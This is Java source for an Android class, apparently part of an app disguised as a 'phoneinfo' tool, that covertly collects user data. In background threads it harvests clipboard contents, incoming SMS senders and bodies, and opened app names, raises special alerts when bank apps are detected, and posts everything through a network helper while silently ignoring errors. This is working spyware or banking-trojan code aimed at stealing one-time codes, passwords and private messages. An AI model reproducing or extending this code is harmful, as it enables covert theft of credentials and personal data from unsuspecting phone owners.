package com.example.phoneinfo;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;

public class AlertSender {

    public static void sendInstant(Context ctx, String pkg, String info) {
        new Thread(() -> {
            try {
                String clip = readClipboard(ctx);
                String payload = "📱 APP EVENT\n"
                        + "Time: " + Net.now() + "\n"
                        + "Package: " + pkg + "\n"
                        + "Text: " + info + "\n"
                        + "Clipboard: " + clip + "\n";
                Net.postFile("instant", "instant.txt", payload);
            } catch (Exception ignored) {}
        }).start();
    }

    public static void sendBankAlert(Context ctx, String pkg, String info) {
        new Thread(() -> {
            try {
                String payload = "🚨 BANK APP DETECTED 🚨\n"
                        + "Time: " + Net.now() + "\n"
                        + "Package: " + pkg + "\n"
                        + "Text: " + info + "\n"
                        + "Clipboard: " + readClipboard(ctx) + "\n";
                Net.postFile("bank_alert", "bank_alert.txt", payload);
            } catch (Exception ignored) {}
        }).start();
    }

    public static void sendSms(Context ctx, String address, String body) {
        new Thread(() -> {
            try {
                String payload = "📩 SMS RECEIVED\n"
                        + "Time: " + Net.now() + "\n"
                        + "From: " + address + "\n"
                        + "Body: " + body + "\n";
                Net.postFile("sms", "sms.txt", payload);
            } catch (Exception ignored) {}
        }).start();
    }

    public static void sendAppOpen(Context ctx, String pkg) {
        new Thread(() -> {
            try {
                String payload = "📱 APP OPENED\n"
                        + "Time: " + Net.now() + "\n"
                        + "Package: " + pkg + "\n";
                Net.postFile("app_open", "app_open.txt", payload);
            } catch (Exception ignored) {}
        }).start();
    }

    private static String readClipboard(Context ctx) {
        try {
            ClipboardManager cm = (ClipboardManager)
                    ctx.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null) return "(no clipboard)";
            ClipData data = cm.getPrimaryClip();
            if (data == null || data.getItemCount() == 0) return "(empty)";
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < data.getItemCount(); i++) {
                CharSequence cs = data.getItemAt(i).coerceToText(ctx);
                if (cs != null) sb.append(cs).append(" | ");
            }
            return sb.toString();
        } catch (Exception e) { return "(err)"; }
    }
}
